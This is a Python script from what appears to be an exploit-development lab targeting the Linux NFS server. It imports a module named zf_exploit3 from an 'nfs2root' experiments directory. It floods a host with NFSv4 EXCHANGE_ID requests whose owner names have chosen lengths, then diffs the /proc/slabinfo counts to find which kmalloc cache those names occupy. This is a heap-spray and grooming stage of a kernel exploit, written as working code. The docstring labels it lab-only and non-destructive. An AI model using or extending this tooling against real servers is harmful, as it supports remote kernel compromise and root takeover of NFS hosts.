#!/usr/bin/env python3
"""slab_class.py -- which kmalloc cache does an EXCHANGE_ID owner name use?
Send N EXCHANGE_IDs with owner-name length L (fresh random names) and diff
/proc/slabinfo kmalloc-8/16/32/64 active_objs.  nfsd holds the name via
xdr_netobj_dup(kmemdup, len) in the nfs4_client, so it stays allocated until
the unconfirmed client expires.

LAB ONLY; non-destructive (clients expire on their own).
"""
import os
import re
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else "2049")
N = int(os.environ.get("SLAB_N", "200"))
os.environ["TF_KC"] = "0"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "sc%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/sc_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
if EXP not in sys.path:
    sys.path.insert(0, EXP)
import zf_exploit3 as Z                                       # noqa: E402

CLASSES = ("kmalloc-8", "kmalloc-16", "kmalloc-32", "kmalloc-64", "kmalloc-96")


def slab():
    out = {}
    with open("/proc/slabinfo") as fh:
        for ln in fh:
            p = ln.split()
            if len(p) > 2 and p[0] in CLASSES:
                out[p[0]] = int(p[1])
    return out


def xid(name):
    c = Z.Transport(HOST, PORT, {}, "slab")
    try:
        body = (Z.p32(Z.OP_EXCHANGE_ID) + Z.p64(int.from_bytes(os.urandom(8), "big"))
                + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        c.call(Z.compound(b"", [body]), label="slab_xid")
    finally:
        try:
            c.close()
        except Exception:                                      # noqa: BLE001
            pass


def phase(L, n=N):
    a = slab()
    for k in range(n):
        nm = (bytes([(0x41 + (k + j) % 26) for j in range(L)]))
        xid(nm)
    time.sleep(0.5)
    b = slab()
    return {c: b.get(c, 0) - a.get(c, 0) for c in CLASSES}


def main():
    print("[*] slab_class N=%d host=%s" % (N, HOST), flush=True)
    for L in (8, 16, 32, 64):
        d = phase(L)
        print("[L=%2d] %s" % (L, {k: v for k, v in d.items() if k in
                                   ("kmalloc-8", "kmalloc-16", "kmalloc-32",
                                    "kmalloc-64")}), flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
